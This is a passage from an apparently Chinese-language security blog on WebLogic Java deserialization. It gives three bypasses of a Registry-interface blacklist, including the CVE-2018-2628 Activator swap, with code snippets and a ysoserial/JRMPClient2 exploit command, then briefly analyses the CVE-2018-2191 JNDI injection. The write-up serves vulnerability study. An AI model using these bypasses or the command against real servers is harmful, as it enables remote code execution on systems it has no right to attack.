```
protected Class<?> resolveProxyClass(String[] interfaces) throws IOException, ClassNotFoundException {
            String[] arr$ = interfaces;
            int len$ = interfaces.length;

            for(int i$ = 0; i$ < len$; ++i$) {
                String intf = arr$[i$];
                if (intf.equals("java.rmi.registry.Registry")) {
                    throw new InvalidObjectException("Unauthorized proxy deserialization");
                }
            }

            return super.resolveProxyClass(interfaces);
```

绕过方法1：直接去去掉Proxy，走resolveClass方法即可

绕过方法2：将接口接口由registry改为Activator（CVE-2018-2628）

```
Object object = Proxy.newProxyInstance(JRMPClient2.class.getClassLoader(), new Class[] { Activator.class }, remoteObjectInvocationHandler);
```

利用方法将发送的序列化请求改为JRMPClient2即可

```
python2 2017-3248.py 127.0.0.1 7001 ysoserial.jar 127.0.0.1 9999 JRMPClient2
```

绕过方法3：用streamMessageImpl对remoteObjectInvocationHandler做一次封装

```
Object object = Proxy.newProxyInstance(JRMPClient.class.getClassLoader(), new Class[] { Registry.class }, remoteObjectInvocationHandler);
return streamMessageImpl(Serializer.serialize(object));
```

## CVE-2018-2191

主要是利用JtaTransactionManager中的lookup方法参数可控，导致反序列化该类之后发生了JNDI注入

![image-20240131163937705](https://ilikeoyt.github.io/image/image-20240131163937705.png)

跟进initUserTransactionAndTransactionManager方法

![image-20240131164121158](https://ilikeoyt.github.io/image/image-20240131164121158.png)

传入lookupUserTransaction方法的参数userTransactionName是可以通过setter方法进行赋值的

![image-20240131164105160](https://ilikeoyt.github.io/image/image-20240131164105160.png)

继续看看lookupUserTransaction方法

![image-20240131164219477](https://ilikeoyt.github.io/image/image-20240131164219477.png)

可控的lookup方法触发JNDI注入

[java–sql注入](https://ilikeoyt.github.io/2024/01/16/java-sql%E6%B3%A8%E5%85%A5/)

[Windows权限维持](https://ilikeoyt.github.io/2024/04/17/Windows%E6%9D%83%E9%99%90%E7%BB%B4%E6%8C%81/)

© 2024 ycxlo

Powered by [Hexo](https://hexo.io/) & [NexT.Muse](https://muse.theme-next.org/)
